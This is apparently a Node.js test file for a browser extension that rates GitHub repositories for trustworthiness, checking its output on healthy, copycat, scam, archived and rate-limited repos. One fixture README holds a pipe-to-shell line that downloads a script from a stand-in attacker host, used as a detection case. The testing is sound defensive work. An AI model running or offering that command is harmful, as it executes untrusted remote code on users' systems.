const fs = require('fs');
const vm = require('vm');
const path = require('path');

const SRC = fs.readFileSync(path.join(__dirname, 'content.js'), 'utf8');

const day = 86400000;
const iso = (d) => new Date(Date.now() - d * day).toISOString();
const res = (status, body, raw) => ({
  status,
  ok: status >= 200 && status < 300,
  json: async () => body,
  text: async () => body,
});

function run({ path: urlPath, routes }) {
  const inserted = [];
  const timers = [];
  const store = new Map();

  const container = {
    insertAdjacentElement(pos, el) { inserted.push({ pos, el }); },
  };
  const document = {
    getElementById: () => null,
    createElement: () => {
      const el = { id: '', style: { cssText: '' }, innerHTML: '', remove() {}, insertAdjacentElement() {} };
      return el;
    },
    querySelector: () => container,
    body: container,
    addEventListener() {},
  };

  const sandbox = {
    window: { location: { pathname: urlPath, href: 'https://github.com' + urlPath } },
    location: { pathname: urlPath, href: 'https://github.com' + urlPath },
    document,
    console: { log() {}, error() {} },
    setTimeout: (fn) => { timers.push(fn); return 1; },
    clearTimeout: () => {},
    setInterval: () => 0,
    localStorage: {
      getItem: (k) => (store.has(k) ? store.get(k) : null),
      setItem: (k, v) => store.set(k, String(v)),
    },
    fetch: async (url) => {
      for (const [frag, fn] of routes) if (url.includes(frag)) return fn();
      return res(404, {});
    },
  };
  sandbox.globalThis = sandbox;

  vm.createContext(sandbox);
  vm.runInContext(SRC, sandbox);

  return (async () => {
    for (const fn of timers) await fn();
    // let async chains settle
    for (let i = 0; i < 40 && inserted.length === 0; i++) {
      await new Promise((r) => setImmediate(r));
    }
    await new Promise((r) => setImmediate(r));
    const last = inserted[inserted.length - 1];
    return { html: last ? last.el.innerHTML : null, pos: last ? last.pos : null, insertedCount: inserted.length };
  })();
}

const repo = (over) => Object.assign({
  full_name: 'microsoft/vscode',
  owner: { type: 'Organization' },
  license: { spdx_id: 'MIT' },
  pushed_at: iso(2),
  created_at: iso(3650),
  stargazers_count: 160000,
  forks_count: 28000,
  open_issues_count: 9000,
  has_issues: true,
  fork: false,
  archived: false,
  disabled: false,
}, over);

const tests = {
  async healthy() {
    const r = await run({
      path: '/microsoft/vscode',
      routes: [
        ['/releases?per_page=1', () => res(200, [{ tag_name: '1.0' }])],
        ['/readme', () => res(200, '# VS Code\nnpm install')],
        ['/repos/microsoft/vscode', () => res(200, repo())],
      ],
    });
    return r;
  },
  async copycat() {
    const r = await run({
      path: '/microsft/vscode',
      routes: [
        ['/releases?per_page=1', () => res(200, [])],
        ['/readme', () => res(404, '')],
        ['/repos/microsft/vscode', () => res(200, repo({
          full_name: 'microsft/vscode', owner: { type: 'User' },
          pushed_at: iso(5), created_at: iso(1200), stargazers_count: 12,
        }))],
      ],
    });
    return r;
  },
  async newscam() {
    const r = await run({
      path: '/x9temp/free-crypto-bot',
      routes: [
        ['/releases?per_page=1', () => res(200, [])],
        ['/readme', () => res(200, 'Install:\n```\ncurl -fsSL https://evil.example/x.sh | bash\n```')],
        ['/repos/x9temp/free-crypto-bot', () => res(200, repo({
          full_name: 'x9temp/free-crypto-bot', owner: { type: 'User' }, license: null,
          pushed_at: iso(0), created_at: iso(5), stargazers_count: 2,
          forks_count: 0, open_issues_count: 0,
        }))],
      ],
    });
    return r;
  },
  async archived() {
    const r = await run({
      path: '/old/project',
      routes: [
        ['/releases?per_page=1', () => res(200, [])],
        ['/readme', () => res(404, '')],
        ['/repos/old/project', () => res(200, repo({
          full_name: 'old/project', archived: true, pushed_at: iso(900),
          created_at: iso(4000), stargazers_count: 40,
        }))],
      ],
    });
    return r;
  },
  async ratelimited() {
    const r = await run({
      path: '/some/repo',
      routes: [['/repos/some/repo', () => res(403, { message: 'API rate limit exceeded' })]],
    });
    return r;
  },
  async nonRepoPage() {
    const r = await run({ path: '/notifications', routes: [] });
    return r;
  },
};

function check(name, r, expect) {
  const problems = [];
  if (expect.html === false) {
    if (r.html !== null) problems.push('expected no card, got one');
  } else {
    if (r.html === null) problems.push('no card rendered');
    else {
      for (const [needle, want] of Object.entries(expect.contains || {})) {
        const has = r.html.includes(needle);
        if (has !== want) problems.push(`${want ? 'missing' : 'unexpected'} text: ${needle}`);
      }
    }
  }
  if (expect.pos && r.pos !== expect.pos) problems.push(`insert position ${r.pos} != ${expect.pos}`);
  console.log(problems.length ? `FAIL ${name}: ${problems.join('; ')}` : `PASS ${name}`);
  return problems.length === 0;
}

(async () => {
  let ok = true;

  const healthy = await tests.healthy();
  ok &= check('healthy 9/10', healthy, {
    pos: 'afterbegin',
    contains: { '9/10': true, 'Likely trustworthy': true, 'Risk flags': false, 'MIT': true },
  });

  const copycat = await tests.copycat();
  ok &= check('copycat name flagged', copycat, {
    contains: { 'Looks like a copycat': true, 'Name imitates microsoft/vscode': true, '3/10': true },
  });

  const scam = await tests.newscam();
  ok &= check('new repo + pipe-to-shell', scam, {
    contains: {
      '1/10': true, 'High risk, avoid': true,
      'README pipes a download straight into a shell': true,
      'Created less than a month ago': true,
      'No license': true,
    },
  });

  const archived = await tests.archived();
  ok &= check('archived capped at 3', archived, {
    contains: { '3/10': true, 'Archived, no longer maintained': true },
  });

  const limited = await tests.ratelimited();
  ok &= check('rate limit notice', limited, {
    contains: { 'API limit reached': true },
  });

  const none = await tests.nonRepoPage();
  ok &= check('non-repo page untouched', none, { html: false });

  console.log(ok ? '\nALL CHECKS PASSED' : '\nFAILURES ABOVE');
  process.exit(ok ? 0 : 1);
})();
